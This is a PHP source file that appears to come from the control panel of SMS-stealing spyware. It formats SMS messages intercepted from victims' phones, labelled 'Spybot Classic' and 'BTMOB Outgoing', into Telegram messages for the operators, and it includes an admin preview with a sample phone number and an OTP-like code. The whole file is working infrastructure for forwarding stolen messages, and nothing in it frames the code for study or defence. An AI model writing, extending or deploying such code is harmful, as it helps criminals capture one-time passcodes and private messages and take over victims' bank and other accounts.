<?php
/**
 * Telegram SMS intercept message formats (selectable from /formats).
 */

const SMS_TG_FORMAT_CLASSIC   = 'spybot_classic';
const SMS_TG_FORMAT_BTMOB     = 'btmob_outgoing';

function smsTelegramFormatSettingsPath(): string
{
    return dirname(__DIR__) . '/data/telegram_sms_format_settings.json';
}

function getSmsTelegramFormatCatalog(): array
{
    return [
        SMS_TG_FORMAT_CLASSIC => [
            'id'          => SMS_TG_FORMAT_CLASSIC,
            'label'       => 'Spybot Classic',
            'description' => 'Compact HTML layout with To / Message labels (current default).',
        ],
        SMS_TG_FORMAT_BTMOB => [
            'id'          => SMS_TG_FORMAT_BTMOB,
            'label'       => 'BTMOB Outgoing',
            'description' => 'Intercepted Outgoing SMS header with @ handle and tap-to-copy blocks.',
        ],
    ];
}

function getSmsTelegramFormatSettings(): array
{
    $defaults = [
        'active_format' => SMS_TG_FORMAT_CLASSIC,
        'btmob_handle'  => 'BTMOB_77',
    ];

    $path = smsTelegramFormatSettingsPath();
    if (!is_file($path)) {
        return $defaults;
    }

    $raw = @file_get_contents($path);
    if ($raw === false) {
        return $defaults;
    }

    $data = json_decode($raw, true);
    if (!is_array($data)) {
        return $defaults;
    }

    return array_merge($defaults, $data);
}

function saveSmsTelegramFormatSettings(string $activeFormat, string $btmobHandle = 'BTMOB_77'): bool
{
    $catalog = getSmsTelegramFormatCatalog();
    if (!isset($catalog[$activeFormat])) {
        return false;
    }

    $handle = trim($btmobHandle);
    $handle = ltrim($handle, '@');
    if ($handle === '') {
        $handle = 'BTMOB_77';
    }
    if (!preg_match('/^[A-Za-z0-9_]{2,64}$/', $handle)) {
        return false;
    }

    $dir = dirname(smsTelegramFormatSettingsPath());
    if (!is_dir($dir) && !@mkdir($dir, 0755, true) && !is_dir($dir)) {
        return false;
    }

    $payload = [
        'active_format' => $activeFormat,
        'btmob_handle'  => $handle,
        'updated_at'    => date('c'),
    ];

    return file_put_contents(
        smsTelegramFormatSettingsPath(),
        json_encode($payload, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE)
    ) !== false;
}

function getActiveSmsTelegramFormatId(): string
{
    $settings = getSmsTelegramFormatSettings();
    $id = $settings['active_format'] ?? SMS_TG_FORMAT_CLASSIC;
    return isset(getSmsTelegramFormatCatalog()[$id]) ? $id : SMS_TG_FORMAT_CLASSIC;
}

/**
 * Build Telegram HTML message body for an intercepted SMS.
 */
function buildSmsTelegramInterceptMessage(
    string $sender,
    string $smsBody,
    ?string $formatId = null
): string {
    $settings = getSmsTelegramFormatSettings();
    $formatId = $formatId ?? getActiveSmsTelegramFormatId();
    $senderEsc = htmlspecialchars($sender, ENT_QUOTES | ENT_HTML5, 'UTF-8');
    $bodyEsc   = htmlspecialchars($smsBody, ENT_QUOTES | ENT_HTML5, 'UTF-8');

    if ($formatId === SMS_TG_FORMAT_BTMOB) {
        $handle = preg_replace('/[^A-Za-z0-9_]/', '', (string)($settings['btmob_handle'] ?? 'BTMOB_77'));
        if ($handle === '') {
            $handle = 'BTMOB_77';
        }

        $text  = "📱 Intercepted Outgoing SMS @{$handle}\n\n";
        $text .= "To (Tap to copy):\n";
        $text .= "<code>{$senderEsc}</code>\n\n";
        $text .= "Body (Tap to copy):\n";
        $text .= "<code>{$bodyEsc}</code>";
        return $text;
    }

    // spybot_classic (default)
    $text  = "📱 SMS Intercepted\n\n";
    $text .= "📞To:<code>{$senderEsc}</code>\n\n";
    $text .= "💬Message:<code>{$bodyEsc}</code>";
    return $text;
}

/**
 * Plain-text preview for the formats admin UI (no HTML).
 */
function previewSmsTelegramInterceptMessage(
    string $formatId,
    string $btmobHandle,
    string $sampleTo = '+918448820274',
    string $sampleBody = 'JUPITER AABrFBy1qEGWnAJXGHRAwhqLx9WewkPhWpj9SYPjIQ=='
): string {
  if ($formatId === SMS_TG_FORMAT_BTMOB) {
        $handle = ltrim(trim($btmobHandle), '@');
        if ($handle === '') {
            $handle = 'BTMOB_77';
        }
        return "📱 Intercepted Outgoing SMS @{$handle}\n\n"
            . "To (Tap to copy):\n{$sampleTo}\n\n"
            . "Body (Tap to copy):\n{$sampleBody}";
    }

    return "📱 SMS Intercepted\n\n📞To:{$sampleTo}\n\n💬Message:{$sampleBody}";
}